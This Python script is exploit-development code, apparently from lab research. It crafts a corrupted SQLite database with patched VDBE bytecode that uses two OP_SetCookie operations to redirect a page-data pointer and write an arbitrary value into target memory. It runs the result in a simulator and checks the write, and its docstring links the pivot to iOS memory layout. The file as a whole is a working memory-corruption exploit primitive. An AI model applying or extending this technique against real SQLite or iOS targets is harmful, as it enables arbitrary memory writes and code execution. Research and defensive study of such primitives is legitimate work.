#!/usr/bin/env python3
"""pivot_experiment.py - two-step OP_SetCookie pivot (lab, x86_64, XZone simule).

op0: OP_SetCookie P1=2 P2=1069 (low32 de MemPage.aData) <- (canary_low - 36)
op1: OP_SetCookie P1=2 P2=0    -> put4byte(*(aData) + 36) = V   (canary page)
op2: OP_Halt

The canary page is mmap'ed by sim_pivot at (heap high32 | XZ_PIVOT_LOW), so a
low32-only rewrite of aData reaches it, as on iOS the dyld shared cache
(0x1_9e790000) and the heap (0x1_6f......) share the high 32 bits = 1.
Prints the canary before/after.  Logs to ./pivot_logs/.
"""
import os, subprocess, sys, importlib.util
HERE = os.path.dirname(os.path.abspath(__file__))
WORK = os.environ.get('WORK', '/tmp/vdbe-rop')
SIM = os.path.join(WORK, 'sim_pivot')
SQLITE = os.environ.get('SQLITE', '/tmp/heap-prim/sqlite3_354')
RUN = os.path.join(WORK, 'pivot')
OUT = os.path.join(HERE, 'pivot_logs')
os.makedirs(RUN, exist_ok=True); os.makedirs(OUT, exist_ok=True)
sys.path.insert(0, HERE)
import gen_rop2 as G2
_spec = importlib.util.spec_from_file_location('gen_rop', os.path.join(HERE, '..', 'vdbe-target', 'gen_vdbe.py'))
G = importlib.util.module_from_spec(_spec); _spec.loader.exec_module(G)

def s32(x):
    x &= 0xffffffff
    return x - 0x100000000 if x >= 0x80000000 else x

def be32(x):
    return int.from_bytes(x.to_bytes(4, 'big'), 'little')

CANARY_LOW = 0x40000000
VALUE = 0xCAFEBABE

def build(db, d_low, value):
    for f in (db,):
        try: os.remove(f)
        except FileNotFoundError: pass
    ops = (G.op(101, p1=2, p2=1069, p3=s32(be32(d_low))),
           G.op(101, p1=2, p2=0, p3=s32(be32(value))),
           G.op(G.OP_HALT, p1=0, p2=0))
    payload = G2.payload_from_ops(*ops)
    T = G.make_db(db, G.R_DEF, G.K_DEF, SQLITE)
    G.corrupt_and_patch(db, T, payload)
    G.add_n_and_trap(db, SQLITE, 3)

def main():
    db = os.path.join(RUN, 'pivot.db'); out = os.path.join(RUN, 'pivot_out.db')
    for f in (db, out):
        try: os.remove(f)
        except FileNotFoundError: pass
    d_low = (CANARY_LOW - 36) & 0xffffffff
    build(db, d_low, VALUE)
    env = dict(os.environ, XZ_PIVOT_LOW='%x' % CANARY_LOW)
    p = subprocess.run([SIM, 'run', db, out], capture_output=True, env=env, timeout=60)
    log = (p.stdout + p.stderr).decode('utf-8', 'replace')
    open(os.path.join(OUT, 'pivot.log'), 'w').write(log)
    print(log)
    ok = ('XZ_PIVOT_VALUE=%08x' % VALUE) in log
    print('PIVOT', 'OK' if ok else 'FAIL', 'rc=%d' % p.returncode)
    return 0 if ok else 1

if __name__ == '__main__':
    sys.exit(main())
